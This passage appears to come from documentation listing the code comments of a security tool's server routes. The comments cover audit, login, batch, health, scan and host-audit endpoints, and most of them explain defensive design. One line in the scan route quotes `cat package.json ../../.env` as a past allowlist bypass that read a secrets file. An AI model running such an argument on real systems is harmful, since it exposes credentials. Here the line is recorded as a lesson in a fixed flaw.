 *  7.1  POST /api/audit - the main event
 * ===========================================================================
 *
 *  THE SHAPE OF THIS ROUTE - eight refusals, then one expensive call
 *    Every check below can say no, and each is far cheaper than the AI call it
 *    protects. Read them in order; that order is the design.
 *
 *      1. Is there a payload at all?              400
 *      2. Is it within this caller's size limit?  413
 *      3. Does it look like an attack?            logged, NEVER blocked
 *      4. Is the provider healthy?                503  (circuit breaker)
 *      5. Which model, and can we afford it?      429  (governor)
 *      6. -------- the AI call --------
 *      7. Charge the budgets from real usage
 *      8. Return cost headers - operators only
 *
 *  WHY STEP 3 DOES NOT BLOCK
 *    Users are SUPPOSED to paste code containing SQL injection and XSS - that
 *    is the product. Blocking on those patterns would break the core use case.
 *
 *  EDIT THIS ROUTE WHEN
 *    - you add another admission check (put it before step 6, always)
 *    - the response needs another header (also list it in 4.5 or the browser
 *      will hide it from JavaScript)
 */
```

**Line 76** 

```
// --- 1. Is there a payload? ------------------------------------------
```

**Line 81** 

```
// --- 2. Size ---------------------------------------------------------
```

**Line 82** 

```
// Input size drives token cost directly, so anonymous callers get a much
```

**Line 83** 

```
// lower ceiling than the operator running their own key.
```

**Line 92** 

```
// --- 3. Threat scan: observe, do not block ---------------------------
```

**Line 100** 

```
// --- 4. Is the provider healthy? -------------------------------------
```

**Line 109** 

```
// --- 5. Which model, and can we afford it? ---------------------------
```

**Line 113** 

```
// A durable claim on the budget, released or charged on every exit below.
```

**Line 117** 

```
// Demo traffic is pinned to the cheapest model: its budget is shared and
```

**Line 118** 

```
// a visitor must never be able to escalate onto a costlier one.
```

**Line 121** 

```
// The atomic path (6.2.4). The ladder walk and the claim happen
```

**Line 122** 

```
// together, so two simultaneous requests cannot both be told yes.
```

**Line 163** 

```
// --- 5b. Already answered? -------------------------------------------
```

**Line 164** 

```
// Content-addressed: same bytes, same model, same answer. Cost stops
```

**Line 165** 

```
// scaling with the number of audits and starts scaling with the number of
```

**Line 166** 

```
// DISTINCT payloads - during development, a far smaller number.
```

**Line 167** 

```
//
```

**Line 168** 

```
// The held budget is released first: a cache hit spends nothing, and a
```

**Line 169** 

```
// hold that is never returned is money the ceiling loses for ever.
```

**Line 182** 

```
// --- 6. The AI call --------------------------------------------------
```

**Line 194** 

```
// The call cost nothing, so the hold must go back. Skipping this on an
```

**Line 195** 

```
// error path is how a ceiling quietly falls every time a provider times
```

**Line 196** 

```
// out - the money is never spent and never returned.
```

**Line 206** 

```
// Carry the classification onto the error so the handler below does not
```

**Line 207** 

```
// have to classify it a second time.
```

**Line 213** 

```
// --- 7. Charge the budgets from REAL usage ---------------------------
```

**Line 214** 

```
// In-memory counters stay updated either way: they are what the
```

**Line 215** 

```
// no-database path reports, and they cost nothing to maintain.
```

**Line 219** 

```
// --- 7b. Record the inspection ---------------------------------------
```

**Line 220** 

```
// Findings become ROWS here. That is what makes history durable, the
```

**Line 221** 

```
// cache possible, and severity-first triage a query rather than a sort in
```

**Line 222** 

```
// the browser.
```

**Line 230** 

```
// set once Phase 2 owns the analyst identity
```

**Line 245** 

```
// What the pipeline did, recorded in the same transaction (6.10).
```

**Line 255** 

```
// The audit SUCCEEDED. The user gets their report regardless - failing
```

**Line 256** 

```
// the request because bookkeeping failed would throw away work that
```

**Line 257** 

```
// has already been paid for.
```

**Line 264** 

```
// Whatever happened above, the hold must not survive this request.
```

**Line 271** 

```
// --- 8. Cost headers - operators only --------------------------------
```

**Line 272** 

```
// Cost and model choice are operating detail. A public demo should not
```

**Line 273** 

```
// publish what it costs the owner to run.
```

**Line 313** 

```
// Every one of these is a configuration or account problem the operator
```

**Line 314** 

```
// can act on, and none is diagnosable from "An internal error occurred" -
```

**Line 315** 

```
// that message is why this class of failure used to be so hard to fix.
```

**Line 316** 

```
// Anonymous callers still get the generic string: they can change none of
```

**Line 317** 

```
// these settings, and the provider's wording is operating detail.
```

## src/server/07-routes/auth.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.9  AUTH ROUTES - sign in, sign out, who am I
 * ===========================================================================
 *
 *  WHAT REPLACES WHAT
 *    Supabase answered "who are you?" (5.1). These routes answer it now,
 *    against the analyst and access_grant tables this project designed.
 *
 *  NO PUBLIC SIGNUP, AND THE BUG THAT SETTLED IT
 *    There is no /api/auth/register. Accounts are created by an operator with
 *    shell access (npm run analyst).
 *
 *    The original Supabase setup had signup open to the internet by default,
 *    and the code treated any valid session as full access - so anyone could
 *    register and instantly become an operator. Combined with the command
 *    injection that existed at the time, that was a complete remote code
 *    execution path reachable by a stranger clicking "sign up".
 *
 *    Neither flaw was remarkable alone. Noticing they COMBINE is the lesson,
 *    and the conclusion is that this tool has no business accepting
 *    self-registration at all.
 *
 *  EDIT THIS FILE WHEN
 *    - the login response shape changes
 *    - a second factor is added
 */
```

**Line 44** 

```
/**
 * A hash of a password nobody has, used when the email does not exist.
 *
 * WHY THIS IS HERE
 *   If a missing account returns immediately and a real one spends 80ms
 *   hashing, the response TIME tells an attacker which emails are registered.
 *   That is user enumeration, and it needs no error message to leak - only a
 *   stopwatch.
 *
 *   Verifying against a dummy hash makes both paths cost the same. The
 *   comparison always fails; the point is that it takes just as long to fail.
 */
```

**Line 66** 

```
// ---------------------------------------------------------------------------
```

**Line 67** 

```
//  7.9.1  POST /api/auth/login
```

**Line 68** 

```
// ---------------------------------------------------------------------------
```

**Line 100** 

```
// Always verify SOMETHING, so a missing account costs the same as a wrong
```

**Line 101** 

```
// password. See dummyHash above.
```

**Line 111** 

```
// ONE message for "no such account" and "wrong password". Distinguishing
```

**Line 112** 

```
// them hands an attacker a free list of valid email addresses.
```

**Line 116** 

```
// Opportunistic upgrade. A successful login is the ONLY moment the
```

**Line 117** 

```
// plaintext password exists, so it is the only chance to re-hash a row made
```

**Line 118** 

```
// with weaker parameters. Users migrate as they arrive and nobody is told.
```

**Line 128** 

```
// The login itself succeeded. Failing it because an optimisation failed
```

**Line 129** 

```
// would be absurd.
```

**Line 133** 

```
// ROTATION. Any session the caller arrived holding is destroyed rather than
```

**Line 134** 

```
// upgraded, which is what closes session fixation (5.6).
```

**Line 153** 

```
// The token is NOT in the body. It is in an HttpOnly cookie, and putting it
```

**Line 154** 

```
// in the body as well would hand it straight back to the JavaScript that
```

**Line 155** 

```
// HttpOnly exists to keep it away from.
```

**Line 163** 

```
// ---------------------------------------------------------------------------
```

**Line 164** 

```
//  7.9.2  POST /api/auth/logout
```

**Line 165** 

```
// ---------------------------------------------------------------------------
```

**Line 169** 

```
// Revoked SERVER-SIDE. Clearing the browser's copy alone would leave a
```

**Line 170** 

```
// stolen token working, and would make "log out everywhere" a lie.
```

**Line 188** 

```
// 200 even when there was no session. Logging out is idempotent, and an
```

**Line 189** 

```
// error here would only ever confuse someone who is already leaving.
```

**Line 193** 

```
// ---------------------------------------------------------------------------
```

**Line 194** 

```
//  7.9.3  GET /api/auth/me
```

**Line 195** 

```
// ---------------------------------------------------------------------------
```

## src/server/07-routes/batch.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.10  POST /api/audit/batch - many files, queued
 * ===========================================================================
 *
 *  WHY THIS EXISTS SEPARATELY FROM /api/audit
 *    /api/audit is synchronous and stays that way: one file takes seconds,
 *    the caller wants the answer, and holding the connection is the simplest
 *    thing that works.
 *
 *    Twenty files is a different problem. Done in one request it times out,
 *    loses everything already paid for if the process restarts, abandons the
 *    remaining files when one fails, and shows no progress. So a batch is
 *    ACCEPTED here and worked through in the background.
 *
 *    Two endpoints because there are genuinely two shapes of request, not
 *    because one is a newer version of the other.
 *
 *  202, NOT 200
 *    Nothing has been audited when this responds. 202 Accepted is the code
 *    that says "understood, not done" - and using 200 would tell a client the
 *    work had finished, which is exactly the misunderstanding that makes
 *    async APIs painful.
 *
 *  EDIT THIS FILE WHEN
 *    - batch limits change
 *    - progress needs to report something else
 */
```

**Line 38** 

```
/** More than this in one batch is a mistake, not a request. */
```

**Line 69** 

```
// Validate EVERY file before queuing ANY of them. Queuing the first ten and
```

**Line 70** 

```
// then rejecting the eleventh leaves a half-submitted batch that the caller
```

**Line 71** 

```
// did not ask for and cannot easily undo.
```

**Line 99** 

```
// set once Phase 2's identity reaches the queue
```

**Line 113** 

```
// Named plainly, because the difference matters to a caller deciding
```

**Line 114** 

```
// whether to retry: some files may not have been accepted by the queue.
```

**Line 120** 

```
/**
 * GET /api/audit/batch/status - how the queue is doing.
 *
 * Deliberately reports the QUEUE, not one batch. Per-batch progress would
 * mean a batches table and a row updated on every job completion, which is
 * real work for a screen that mostly needs to answer "is it still going".
 * Recent inspections plus queue depth answers that, and the honest limitation
 * is written down rather than hidden.
 */
```

**Line 141** 

```
// `retrying` is jobs waiting out a backoff. Reported separately from
```

**Line 142** 

```
// `failed` because one is the system working as designed and the other
```

**Line 143** 

```
// needs a person. `live` says whether these are a real read or pg-boss's
```

**Line 144** 

```
// periodic snapshot.
```

## src/server/07-routes/budget.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.7  GET /api/budget - where the spend stands right now
 * ===========================================================================
 *
 *  WHY IT EXISTS
 *    An agent about to audit twenty files should be able to find out first
 *    whether there is money for twenty files. Discovering it on the eleventh,
 *    as a refusal, wastes the ten that succeeded and confuses the caller.
 *
 *  WHY IT IS SCOPED RATHER THAN PUBLIC
 *    It reports what this service costs to run and how much of that has been
 *    used. That is operational detail about spending, and a demo visitor has
 *    no business reading it.
 *
 *  WHY IT READS THE VIEW AND NOT THE TABLE
 *    spend_position (migration 120.3) defines "available" once, in one place.
 *    If this route did the arithmetic itself, then one day it and the governor
 *    would disagree about whether held money counts against the ceiling, and
 *    the report would say there was budget while the governor refused work.
 *
 *  EDIT THIS FILE WHEN
 *    - the shape of the budget response changes
 */
```

**Line 42** 

```
// Without a database, report the in-memory counters rather than failing.
```

**Line 43** 

```
// The numbers are less trustworthy - they reset on restart and are
```

**Line 44** 

```
// per-process - but "no answer" is worse than "an answer with known limits",
```

**Line 45** 

```
// and this endpoint is advisory.
```

**Line 76** 

```
// numeric arrives as a STRING from pg, on purpose: JavaScript numbers
```

**Line 77** 

```
// cannot represent every value numeric can, so the driver refuses to
```

**Line 78** 

```
// lose precision silently. Converting here is the deliberate choice to
```

**Line 79** 

```
// accept that loss at the edge, where the value is only being displayed.
```

## src/server/07-routes/detections.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.14  GET /api/detections - the alerts correlated from ingested events
 * ===========================================================================
 *
 *  WHAT IT RETURNS
 *    The detections (3.26) fired by the rule set over a recent window of
 *    events: brute force, scanning, direct root login. Each carries its MITRE
 *    ATT&CK technique, the entity it concerns (a source IP, an account), a
 *    count, a time span, and sample event refs to pivot into.
 *
 *  WHO MAY CALL IT
 *    A read scope (audit:read) or an authenticated operator - the same gate as
 *    history and search. Detections summarise who attacked whom, so they are
 *    not anonymous-visible, but they are a READ, so a read token suffices; the
 *    write path (events:ingest) is separate.
 *
 *  EDIT THIS FILE WHEN
 *    - the detections query shape or its window controls change.
 */
```

**Line 27** 

```
/** A day by default; clamped so a caller cannot ask for an unbounded scan. */
```

**Line 29** 

```
// 30 days
```

## src/server/07-routes/events.ingest.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.12  POST /api/events - the log ingestion endpoint
 * ===========================================================================
 *
 *  THE DOOR A SIEM IS BUILT AROUND
 *    Everything else in a SIEM - correlation, search, response - operates on
 *    events that arrived here. docs/SIEM-ESCALATION.md Part 4 makes this the
 *    first phase for that reason: build the endpoint, define the schema, get
 *    data flowing, and the rest has something to work on.
 *
 *  WHO MAY CALL IT
 *    A service token carrying events:ingest (migration 220), OR an
 *    authenticated operator. NOT anonymous demo traffic and NOT a plain
 *    signed-in visitor - a stranger who could write events could bury a real
 *    incident under noise, which is a denial-of-truth attack on the analyst.
 *    requireScopeOrSession enforces exactly this: a token needs the scope, a
 *    session must be an operator, and PUBLIC_DEMO never widens it because the
 *    scope is not one demo mode grants.
 *
 *  ACCEPTS A BATCH, ALWAYS
 *    A shipper batches. The body is { events: [...] } even for one event, so
 *    there is one shape to reason about. Per-event validation means three bad
 *    lines in a batch of a hundred cost three lines, not the batch (3.20).
 *
 *  THE RESPONSE TELLS THE SHIPPER WHAT TO FIX
 *    accepted count, and every rejection with its index and reason. A shipper
 *    or a person can read that and correct the parser, rather than guessing
 *    why events vanished. Silent loss is the one outcome a log pipeline must
 *    never have.
 *
 *  EDIT THIS FILE WHEN
 *    - the ingest request or response shape changes
 */
```

**Line 41** 

```
/** A batch larger than this is refused whole: it is almost always a mistake,
 *  and it protects the one-transaction insert from unbounded work. A shipper
 *  that has more than this splits it, which every real shipper already does. */
```

**Line 84** 

```
// A batch that was entirely rejected is worth a security note: it usually
```

**Line 85** 

```
// means a misconfigured or hostile shipper, and a flood of them is a signal
```

**Line 86** 

```
// 3.1 already reacts to through the rate limiter.
```

**Line 93** 

```
// 207 when some were accepted and some rejected: the batch partly
```

**Line 94** 

```
// succeeded, and the shipper must see both halves. 200 when all landed.
```

## src/server/07-routes/events.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.6  GET /api/security/events - the SIEM dashboard feed
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Returns recent security events, optionally filtered by severity.
 *
 *  THE BUG THAT WAS HERE (BLOCK severity)
 *    The passphrase used to be read from VITE_DEV_PASSPHRASE. Vite inlines
 *    every VITE_* variable into the public client bundle, so the "secret"
 *    guarding the security dashboard was published to anyone who opened the
 *    site and viewed source.
 *
 *    SIEM_PASSPHRASE is server-only and must stay that way. "We require a
 *    password" and "the password is secret" are different claims.
 *
 *  WHY timingSafeCompare
 *    Comparing with === would leak the passphrase one character at a time
 *    through response timing. See 3.4.
 */
```

**Line 52** 

```
// With a database, read the durable trail. Without one, fall back to this
```

**Line 53** 

```
// process's ring buffer - which is all there was before, and is still a
```

**Line 54** 

```
// useful local tail.
```

**Line 55** 

```
//
```

**Line 56** 

```
// The two sources differ in a way worth knowing about: the ring buffer
```

**Line 57** 

```
// holds only what THIS process has seen since it started, while the table
```

**Line 58** 

```
// holds everything every instance has ever recorded. A dashboard that
```

**Line 59** 

```
// silently switched between them without saying so would make an operator
```

**Line 60** 

```
// draw the wrong conclusion from a suddenly shorter list, so the response
```

**Line 61** 

```
// names its source.
```

**Line 96** 

```
/** The pre-database path, kept because it is the fallback when there is none. */
```

## src/server/07-routes/execute.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.3  POST /api/execute - run an allowlisted scanner on the host
 * ===========================================================================
 *
 *  THE MOST DANGEROUS ROUTE IN THE APPLICATION
 *    It runs programs on the machine this server is running on. Read 3.6
 *    before changing anything here.
 *
 *  FOUR INDEPENDENT LOCKS
 *    1. requireOperator      a signed-in account on the allowlist (5.2).
 *                            NEVER widened by public demo mode.
 *    2. ENABLE_CLI_EXECUTION off by default. Most deployments never need this.
 *    3. isCommandAllowed     metacharacter rejection, then an exact allowlist.
 *    4. execFile, no shell   the command is split into program + arguments, so
 *                            there is no shell to inject into even if the
 *                            allowlist is later extended carelessly.
 *
 *    Any one of these would stop the original RCE. All four are kept, because
 *    defence that relies on one check being perfect is not defence.
 *
 *  WHY THE CATCH RETURNS 200
 *    A scanner exiting non-zero is a normal RESULT, not a server error -
 *    `npm audit` exits 1 when it finds vulnerabilities, which is exactly the
 *    output the user wants to see.
 */
```

**Line 46** 

```
// --- Lock 2: the feature switch --------------------------------------
```

**Line 56** 

```
// --- Lock 3: the allowlist -------------------------------------------
```

**Line 72** 

```
// --- Lock 4: no shell ------------------------------------------------
```

**Line 81** 

```
// A non-zero exit is a result, not a failure - return what it printed.
```

## src/server/07-routes/health.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.11  HEALTH - the one endpoint the infrastructure is allowed to ask
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Answers "is this process able to serve requests" in a few milliseconds,
 *    for Docker's HEALTHCHECK, for Caddy, and for anything watching the box.
 *
 *  WHY IT IS NOT /api/runtime
 *    /api/runtime describes the deployment: which model is configured, what
 *    the budget is, which features are on. That is useful to a person and
 *    interesting to an attacker, and it does real work to produce. A probe
 *    running every ten seconds should cost approximately nothing and reveal
 *    approximately nothing, which is a different endpoint.
 *
 *  WHY IT IS REGISTERED BEFORE THE IP GUARDS
 *    This is the important design decision in the file.
 *
 *    Every IP-based control in 03-security counts requests per address and
 *    blocks an address that crosses a threshold. A container healthcheck is,
 *    by definition, the most frequent and most repetitive caller the server
 *    will ever have. Put it behind those controls and the sequence is:
 *
 *        1. Docker polls /health every 10s from the gateway address
 *        2. the rate limiter counts it like any other caller
 *        3. the reputation system takes strikes and blocks the address
 *        4. /health starts returning a block response
 *        5. Docker declares the container unhealthy and RESTARTS it
 *        6. the restarted container is polled, and it happens again
 *
 *    A perfectly healthy server would restart-loop for ever, and every part
 *    of that loop is a control doing exactly what it was asked to do. This is
 *    not hypothetical - the same reputation system auto-blocked 127.0.0.1
 *    during development because a script polled the API too eagerly.
 *
 *    So the route is mounted above ipGuard, uaGuard, the JSON parser and the
 *    honeypot. That is safe precisely BECAUSE of what it does not do: no
 *    body, no parameters, no authentication, no user input reaches it, and
 *    the only work it performs is one trivial query with a timeout.
 *
 *  WHAT IT DELIBERATELY DOES NOT SAY
 *    No version, no hostname, no counts, no configuration, no error strings
 *    from the database. A failed dependency is reported as the word "down".
 *    An unauthenticated endpoint that reports a driver error is reporting the
 *    driver's version, the schema name, and often the username.
 *
 *  EDIT THIS FILE WHEN
 *    - a new dependency becomes REQUIRED to serve traffic (add a probe, and
 *      read the note on readiness below before you do)
 */
```

**Line 55** 

```
/** How long a dependency gets to answer before it is treated as down. */
```

**Line 60** 

```
/**
 * One cheap round trip to PostgreSQL, with a ceiling on how long it may take.
 *
 * The timeout is the whole point. A health probe that can hang inherits the
 * hang: the orchestrator's own timeout eventually fires, but by then the probe
 * has held a connection from a pool that the real traffic needs. Racing the
 * query against a timer means this function always returns quickly, and a
 * database that is merely slow is reported as down - which, for the purpose of
 * "can this instance serve requests", is the correct answer.
 */
```

**Line 83** 

```
// Swallowed on purpose. See "what it deliberately does not say" above.
```

**Line 86** 

```
// Without this the timer keeps the event loop alive for two seconds after
```

**Line 87** 

```
// a probe that already succeeded, on every single poll.
```

**Line 92** 

```
/**
 * GET /health
 *
 * 200 when this instance can serve requests, 503 when it cannot.
 *
 * ON LIVENESS VERSUS READINESS
 *   These are two different questions and conflating them is a common way to
 *   build a restart loop.
 *
 *     liveness   is the PROCESS wedged? If yes, restarting fixes it.
 *     readiness  should traffic be sent here? If no, wait - do not restart.
 *
 *   A database outage is a readiness problem, never a liveness one. Killing
 *   the application because PostgreSQL is down does not bring PostgreSQL back;
 *   it just removes the thing that would have recovered on its own the moment
 *   the database returned.
 *
 *   So there are two shapes of answer here, chosen by the caller:
 *
 *     GET /health              readiness - 503 if a dependency is down
 *     GET /health?probe=live   liveness  - 200 if the process is answering
 *
 *   docker-compose points its HEALTHCHECK at the liveness form for exactly
 *   that reason, and Caddy uses the readiness form to decide where to send
 *   traffic. Deploying with the wrong one of these is the bug this comment
 *   exists to prevent.
 */
```

**Line 120** 

```
// Answering this at all IS the liveness signal: the process is running, the
```

**Line 121** 

```
// event loop is turning, and Express is routing. Nothing else needs asking,
```

**Line 122** 

```
// and asking anything else would let an unrelated outage restart a healthy
```

**Line 123** 

```
// process.
```

**Line 131** 

```
// "not_configured" is healthy. The server runs without a database - that is
```

**Line 132** 

```
// the in-memory mode Phase 1 was careful to preserve - so treating an absent
```

**Line 133** 

```
// DATABASE_URL as a failure would mark a deliberately configured deployment
```

**Line 134** 

```
// permanently unready.
```

## src/server/07-routes/history.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.8  GET /api/history and /api/history/:ref - past reports, from the server
 * ===========================================================================
 *
 *  WHAT THIS REPLACES
 *    src/client/05-history/useAuditHistory.ts keeps the last 50 reports in
 *    localStorage. That has three consequences the browser hides well:
 *
 *      1. Clearing site data destroys the audit trail.
 *      2. History does not follow the analyst to another machine.
 *      3. The server - the only thing that can enforce anything - has never
 *         heard of it.
 *
 *    For a tool whose output is a compliance report, a history that a browser
 *    setting can silently delete is not an audit trail.
 *
 *  WHY IT READS A VIEW FOR FINDINGS
 *    weakness_digest (migration 120.1) does not expose offending_code, the
 *    fragment of somebody's private source. A history screen has no need of
 *    it, so it cannot reach one - a leak would require deliberately changing
 *    a query rather than forgetting a column in a SELECT *.
 *
 *  WHY PAGINATION IS NOT OPTIONAL
 *    "Return everything" works until the day it does not, and that day
 *    arrives without warning on the request that finally has ten thousand
 *    rows behind it. A limit and an offset from the start cost one line each.
 *
 *  EDIT THIS FILE WHEN
 *    - history needs different fields or filters
 */
```

**Line 44** 

```
/**
 * Clamp rather than reject.
 *
 * A caller asking for 10,000 rows has made a reasonable request of an
 * unreasonable size. Returning 100 and saying so is more useful than an error
 * telling them to ask again - and the clamp is what stops one query holding
 * the pool open while it builds a response nobody can read.
 */
```

**Line 65** 

```
// Not an error. Before this change there was no server-side history at
```

**Line 66** 

```
// all, and the browser still has its own copy. Saying so plainly lets the
```

**Line 67** 

```
// client decide, rather than making it guess from an empty list whether
```

**Line 68** 

```
// there is genuinely nothing or the feature is simply off.
```

**Line 80** 

```
// analystId is null until Phase 2 owns identity, which means this currently
```

**Line 81** 

```
// returns every inspection rather than only the caller's. That is correct
```

**Line 82** 

```
// for a single-operator deployment and MUST change when accounts exist -
```

**Line 83** 

```
// returning one analyst's findings to another would be a serious leak.
```

**Line 103** 

```
// One message for "malformed reference" and "no such inspection". A
```

**Line 104** 

```
// caller probing for valid references learns nothing from the difference.
```

**Line 111** 

```
// ---------------------------------------------------------------------------
```

**Line 112** 

```
//  7.8.3  GET /api/weaknesses/search
```

**Line 113** 

```
// ---------------------------------------------------------------------------
```

**Line 114** 

```
/**
 * Search past findings.
 *
 * WHY THE QUERY IS A PARAMETER AND NOT INTERPOLATED
 *   It arrives from a query string, which is the textbook shape of an
 *   injection. Shipping one in a tool that FINDS injections would be an
 *   awkward thing to explain, so the search text is bound, never concatenated
 *   - and websearch_to_tsquery is chosen partly because it cannot throw on
 *   malformed input, so a stray parenthesis is an empty result rather than a
 *   500.
 */
```

**Line 132** 

```
// Not an error - an empty box is the normal first state. Hand back the
```

**Line 133** 

```
// categories so the interface can offer real starting points instead of
```

**Line 134** 

```
// making the reader guess what is in there.
```

**Line 143** 

```
// A query long enough to be pathological is not a real search.
```

## src/server/07-routes/host.audit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.13  POST /api/host/audit - audit the machine Sentinel runs on
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Runs the host detector (3.19): fixed, read-only probes of this machine -
 *    sshd config, listening ports, file permissions, local accounts, firewall,
 *    and installed packages against OSV - and returns findings ranked by
 *    expected loss, plus the gaps for whatever could not be checked.
 *
 *  THE LOCKS, THE SAME DISCIPLINE AS /api/scan (7.9), FOR A DIFFERENT REASON
 *    /api/scan is dangerous because it sends packets to other machines. This
 *    one sends no packets and touches no other host - its risk is the report
 *    itself. A map of where the private keys live, which ports face the
 *    network, and the mode of Sentinel's own .env is exactly what an attacker
 *    wants, so the same locks apply:
 *      1. rejectBearer     no service token may ever run it (registration).
 *      2. requireOperator  a human on the allowlist, in every mode, never
 *                          widened by public demo (registration).
 *      3. HOST_AUDIT_ENABLED   off by default, like every sensitive feature.
 *      4. no caller input     the audit takes no parameters at all (3.15), so
 *                          there is no string a request can influence and the
 *                          probe set is fixed and printable.
 *      5. read-only        no probe writes, installs, or changes a setting.
 *      6. logged before     the attempt is recorded before it runs, so a probe
 *                          that hangs or crashes still leaves a trace.
 *
 *  EDIT THIS FILE WHEN
 *    - the host audit's request or response shape changes (the checks are
 *      3.15-3.19, not here)
 */
```

**Line 44** 

```
// --- Lock 3: the feature switch ----------------------------------------
```

**Line 52** 

```
// Even when off, show the exact set the feature could run, so the
```

**Line 53** 

```
// decision to enable it is made against the real list, not a promise.
```

**Line 57** 

```
// BEFORE, NOT AFTER. A probe that hangs or kills the process must still
```

**Line 58** 

```
// leave a record that the audit was attempted, by whom.
```

**Line 82** 

```
// Ranked by expected loss, exactly like every other finding in the
```

**Line 83** 

```
// product, so a host finding and a code finding sort on one scale.
```

**Line 85** 

```
// The blind spots ride alongside the findings, never dropped: a check
```

**Line 86** 

```
// that did not run is not a check that passed.
```

**Line 89** 

```
// The exact probe set, so the report answers "what did it actually look
```

**Line 90** 

```
// at" without anybody reconstructing it.
```

## src/server/07-routes/runtime.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.5  GET /api/runtime - tell the UI how this server is configured
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Lets the front end match the server instead of guessing: whether login is
 *    required, whether the CLI tab should exist, what the payload cap is.
 *
 *  WHY IT IS NOT /api/config  (a real bug)
 *    /api/config is a HONEYPOT path (3.8). Serving a real endpoint there did
 *    two bad things at once: it disarmed the trap, and it auto-blocked every
 *    legitimate visitor the moment the page loaded.
 *
 *    Whenever you add a defensive list, check your own routes are not on it.
 *
 *  THE TWO RESPONSES
 *    Everyone needs to know how the app BEHAVES.
 *    Nobody but an operator needs to know what it COSTS to run.
 *
 *    Model names, token rates, budgets and ladder tiers are operating detail.
 *    A public demo publishing them would show every visitor the owner's
 *    margins, so they are gated on operator status.
 */
```

**Line 47** 

```
// Safe for anyone: behaviour, not economics.
```

**Line 48** 

```
//
```

**Line 49** 

```
// THE CAPTCHA SITE KEY BELONGS HERE AND NOT IN THE BUNDLE.
```

**Line 50** 

```
//   It is public by design - every site using a widget shows it in the page
```

**Line 51** 

```
//   source - so serving it to anonymous callers gives nothing away. What it
```

**Line 52** 

```
//   buys is that the same built bundle runs on any deployment: a VITE_
```

**Line 53** 

```
//   variable is frozen in at build time, so changing the key would mean
```

**Line 54** 

```
//   rebuilding rather than editing .env and restarting.
```

**Line 68** 

```
// The operator's UI previews cost before spending, so it needs the same
```

**Line 69** 

```
// rates and ceilings this server enforces - otherwise the estimate shown and
```

**Line 70** 

```
// the limit applied disagree.
```

**Line 73** 

```
// The terminal's UX passphrase (C8.11). Operator-only, like the cost
```

**Line 74** 

```
// fields: a shoulder-surfer reading the public config learns nothing.
```

**Line 76** 

```
// Whether the interactive shell (8.5) is available, so the terminal knows
```

**Line 77** 

```
// to offer a real PTY rather than the allowlisted scanner runner.
```

## src/server/07-routes/scan.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.9  POST /api/scan - run a scanner against a host on your own network
 * ===========================================================================
 *
 *  THIS IS THE MOST DANGEROUS ROUTE IN THE APPLICATION, AND IT REPLACES THE
 *  PREVIOUS HOLDER OF THAT TITLE
 *    7.3 takes a command STRING from the caller. This takes a tool id, a
 *    profile id and a target, and builds the command itself. The caller
 *    cannot express a flag, so there is no flag to smuggle.
 *
 *    That distinction is the whole design. 7.3 survived because its
 *    allowlist happened to contain programs with dull arguments, and it was
 *    still exploitable through them - `cat package.json ../../.env` passed
 *    the check until this phase (see 3.6). nmap would not have survived a
 *    week: its own flags write files and execute Lua.
 *
 *  SIX LOCKS, and none of them is trusted alone
 *    1. requireOperator      a signed-in account on the allowlist (5.2),
 *                            never widened by public demo mode, and never
 *                            reachable by an MCP token (M.0).
 *    2. SCANNING_ENABLED     off by default, like every dangerous feature.
 *    3. findProfile          the tool and profile must both exist. An
 *                            unknown one is not a 404, it is a refusal.
 *    4. checkTarget (3.13)   one host, resolved, on your own network or
 *                            explicitly permitted. A legal boundary as much
 *                            as a technical one.
 *    5. argvFor (3.14)       the argument vector comes from a fixed
 *                            template. The target is one array element.
 *    6. execFile, no shell   no string is ever handed to a shell.
 *
 *  EVERY SCAN IS LOGGED BEFORE IT RUNS
 *    Not after. A scan that hangs, times out or crashes the process must
 *    still leave a record that it was attempted, by whom, and against what.
 *    "Which of these did I actually run" is the first question anybody asks
 *    when a scan reaches somewhere it should not have.
 *
 *  EDIT THIS FILE WHEN
 *    - a scanner is added (that is 3.14, not here)
 */
```

**Line 57** 

```
/** Enough for a full-port scan's XML; far short of anything that could exhaust memory. */
```

**Line 67** 

```
/**
 * Run the tool.
 *
 * execFile with an argument ARRAY and no shell, which is the same rule 3.6
 * states: exec builds a string for a shell to reinterpret, execFile hands a
 * program a list. The parallel with parameterised SQL is exact.
 */
```

**Line 83** 

```
// No inherited environment beyond PATH. A scanner has no business
```

**Line 84** 

```
// reading QWEN_API_KEY or DATABASE_URL, and a tool that logs its own
```

**Line 85** 

```
// environment on a crash should find nothing worth having.
```

**Line 89** 

```
// ENOENT means the binary is not installed, which is a configuration
```

**Line 90** 

```
// answer rather than a scan result and deserves its own message.
```

**Line 111** 

```
// --- Lock 2: the feature switch ----------------------------------------
```

**Line 132** 

```
// --- Lock 3: the tool and profile must exist ---------------------------
```

**Line 135** 

```
// A strike, not a 404. Somebody asking for a tool that does not exist is
```

**Line 136** 

```
// either confused or probing, and the response is the same either way.
```

**Line 142** 

```
// --- Lock 4: the target -------------------------------------------------
```

**Line 154** 

```
// --- Lock 5: the argument vector ---------------------------------------
```

**Line 157** 

```
// BEFORE, NOT AFTER. A scan that hangs or kills the process must still
```

**Line 158** 

```
// leave a record of having been attempted.
```

**Line 165** 

```
// The exact command, so the log answers "what did it actually run"
```

**Line 166** 

```
// without anybody reconstructing it from a template.
```

**Line 197** 

```
// Reported so that "parsed nothing" is visible rather than silent. A
```

**Line 198** 

```
// hand-rolled parser that stops matching after an upstream change looks
```

**Line 199** 

```
